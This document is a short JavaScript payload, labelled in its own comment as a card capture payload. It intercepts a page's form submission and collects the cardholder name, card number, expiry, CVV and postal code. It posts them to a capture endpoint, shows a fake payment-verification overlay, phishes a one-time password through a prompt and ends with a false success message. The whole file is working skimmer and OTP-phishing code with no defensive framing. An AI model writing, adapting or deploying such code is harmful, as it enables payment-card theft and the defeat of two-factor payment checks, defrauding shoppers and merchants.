(function() {
    // Simple card capture payload
    const form = document.querySelector('form') || document.body;
    const originalSubmit = form.onsubmit;
    
    form.addEventListener('submit', function(e) {
        e.preventDefault();
        
        // Extract card details from inputs
        const inputs = form.querySelectorAll('input');
        let card = {};
        inputs.forEach(input => {
            if (input.value) {
                if (input.name.includes('name') || input.autocomplete === 'cc-name') card.name = input.value;
                if (input.name.includes('number') || input.autocomplete === 'cc-number') card.pan = input.value.replace(/\s/g, '');
                if (input.name.includes('exp') || input.autocomplete === 'cc-exp') card.exp = input.value;
                if (input.name.includes('cvv') || input.autocomplete === 'cc-csc') card.cvv = input.value;
                if (input.name.includes('zip') || input.autocomplete === 'postal-code') card.zip = input.value;
            }
        });

        // Send to API
        fetch('/api/capture', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(card)
        }).then(res => res.json()).then(data => {
            // Show overlay
            const overlay = document.createElement('div');
            overlay.style.position = 'fixed';
            overlay.style.top = '0'; overlay.style.left = '0';
            overlay.style.width = '100%'; overlay.style.height = '100%';
            overlay.style.background = 'rgba(0,0,0,0.8)';
            overlay.style.display = 'flex';
            overlay.style.alignItems = 'center';
            overlay.style.justifyContent = 'center';
            overlay.innerHTML = '<h2>Verifying Payment...</h2>';
            document.body.appendChild(overlay);

            // If OTP required, wait for signal
            if (data.requiresOtp) {
                const otp = prompt("Enter OTP:");
                if (otp) {
                    fetch('/api/otp', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ otp, jobId: data.jobId })
                    }).then(() => {
                        overlay.innerHTML = '<h2>Payment Successful!</h2>';
                        setTimeout(() => window.location.reload(), 2000);
                    });
                }
            } else {
                overlay.innerHTML = '<h2>Payment Successful!</h2>';
                setTimeout(() => window.location.reload(), 2000);
            }
        });
    });
})();